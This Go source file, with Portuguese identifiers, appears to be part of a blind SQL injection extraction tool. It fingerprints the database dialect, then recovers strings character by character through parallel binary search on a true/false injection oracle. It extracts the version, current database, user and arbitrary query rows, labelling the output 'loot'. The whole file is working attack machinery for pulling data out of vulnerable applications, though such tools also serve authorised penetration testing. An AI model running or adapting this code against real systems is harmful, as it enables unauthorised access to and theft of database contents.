package main

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"sync"
)

var errOrcamento = errors.New("orçamento de requisições esgotado (-maxreq)")

func (r *runner) identificaDialeto(ctx context.Context) *Dialect {
	for _, d := range dialetos {
		ok, err := r.perguntaPar(ctx, d.SondaV, d.SondaF)
		if err != nil {
			return nil
		}
		if ok {
			return d
		}
	}
	return nil
}

func (r *runner) autoTesteDialeto(ctx context.Context) error {
	lit := r.d.StrLit("A")

	ok, err := r.perguntaPar(ctx,
		r.d.CharAt(lit, 1)+"=65",
		r.d.CharAt(lit, 1)+"=66")
	if err != nil {
		return err
	}
	if !ok {
		return fmt.Errorf("função de caractere do dialeto %q não responde neste alvo (%s) — "+
			"o dialeto está errado ou a função não existe; force com -dialect",
			r.d.Nome, r.d.CharAt("'A'", 1))
	}

	ok, err = r.perguntaPar(ctx,
		r.d.Length(r.d.StrLit("abc"))+"=3",
		r.d.Length(r.d.StrLit("abc"))+"=4")
	if err != nil {
		return err
	}
	if !ok {
		return fmt.Errorf("função de comprimento do dialeto %q não responde neste alvo (%s)",
			r.d.Nome, r.d.Length("'abc'"))
	}
	return nil
}

func (r *runner) buscaBinaria(ctx context.Context, lo, hi int, teste func(int) (bool, error)) (int, error) {
	for lo < hi {
		meio := (lo + hi) / 2
		maior, err := teste(meio)
		if err != nil {
			return 0, err
		}
		if maior {
			lo = meio + 1
		} else {
			hi = meio
		}
	}
	return lo, nil
}

func (r *runner) inteiro(ctx context.Context, expr string, teto int) (int, error) {
	return r.buscaBinaria(ctx, 0, teto, func(n int) (bool, error) {
		return r.pergunta(ctx, fmt.Sprintf("(%s)>%d", expr, n))
	})
}

func (r *runner) texto(ctx context.Context, expr string) (string, bool, error) {
	n, err := r.inteiro(ctx, r.d.Length(expr), r.cfg.maxLen)
	if err != nil {
		return "", false, err
	}
	if n == 0 {
		return "", true, nil
	}
	if n >= r.cfg.maxLen {
		aviso("[!] comprimento bateu no teto de %d — use -maxlen maior\n", r.cfg.maxLen)
	}

	out := make([]byte, n)
	var wg sync.WaitGroup
	var mu sync.Mutex
	var primeiro error

	for i := 1; i <= n; i++ {
		wg.Add(1)
		go func(pos int) {
			defer wg.Done()
			c, err := r.buscaBinaria(ctx, 0, r.cfg.charMax, func(v int) (bool, error) {
				return r.pergunta(ctx, fmt.Sprintf("%s>%d", r.d.CharAt(expr, pos), v))
			})
			if err != nil {
				mu.Lock()
				if primeiro == nil {
					primeiro = err
				}
				mu.Unlock()
				return
			}
			out[pos-1] = byte(c)
		}(i)
	}
	wg.Wait()
	if primeiro != nil {
		return string(out), false, primeiro
	}

	s := string(out)
	ok, err := r.pergunta(ctx, fmt.Sprintf("(%s)=%s", expr, r.d.StrLit(s)))
	if err != nil {
		return s, false, nil
	}
	return s, ok, nil
}

func (r *runner) lista(ctx context.Context, sql string, max int) ([]string, error) {
	total, err := r.inteiro(ctx, fmt.Sprintf("SELECT COUNT(*) FROM (%s) AS c_%d", sql, r.marca()), 4096)
	if err != nil {
		return nil, err
	}
	if total == 0 {
		return nil, nil
	}
	n := total
	if max > 0 && n > max {
		aviso("[!] %d item(ns) disponíveis, limitando a %d (-max-rows)\n", total, max)
		n = max
	}

	out := make([]string, n)
	var wg sync.WaitGroup
	var mu sync.Mutex
	var primeiro error

	for i := 0; i < n; i++ {
		wg.Add(1)
		go func(off int) {
			defer wg.Done()
			s, ok, err := r.texto(ctx, r.d.Limit(sql, off))
			if err != nil {
				mu.Lock()
				if primeiro == nil {
					primeiro = err
				}
				mu.Unlock()
				return
			}
			if !ok {
				s += "  [NÃO VERIFICADO]"
			}
			out[off] = s
		}(i)
	}
	wg.Wait()
	return out, primeiro
}

func (r *runner) extraiEEmite(ctx context.Context, rotulo, expr string) {
	s, verificado, err := r.texto(ctx, expr)
	if err != nil {
		aviso("[!] %s: %v\n", rotulo, err)
		emit("log", ev{"msg": fmt.Sprintf("%s falhou: %v", rotulo, err), "lvl": "error"})
		return
	}
	marca := ""
	if !verificado {
		marca = "  [NÃO VERIFICADO]"
	}
	humano("%-22s %s%s\n", rotulo+":", s, marca)
	emit("loot", ev{"key": rotulo, "preview": s, "bytes": len(s)})
}

func (r *runner) fingerprint(ctx context.Context) {
	humano("\n== fingerprint ==\n")
	r.extraiEEmite(ctx, "dialeto", r.d.StrLit(r.d.Nome))
	for _, p := range []struct{ rotulo, expr string }{
		{"versao", r.d.Versao},
		{"banco", r.d.BancoAtual},
		{"usuario", r.d.Usuario},
	} {
		r.extraiEEmite(ctx, p.rotulo, "SELECT "+r.d.AsText(p.expr))
	}
}

func (r *runner) concatLinha(cols []coluna) string {
	partes := make([]string, 0, len(cols)*2)
	for i, c := range cols {
		if i > 0 {
			partes = append(partes, r.d.StrLit(sepColuna))
		}
		expr := r.d.Ident(c.nome)
		if c.binaria() {
			expr = r.d.Hex(expr)
		}
		partes = append(partes, r.d.Coalesce(r.d.AsText(expr), r.d.StrLit(marcaNulo)))
	}
	return r.d.Concat(partes...)
}

const (
	sepColuna = "|"
	marcaNulo = "NULL"
)

func partesLinha(s string, n int) ([]string, bool) {
	p := strings.Split(s, sepColuna)
	if len(p) != n {
		return p, false
	}
	return p, true
}
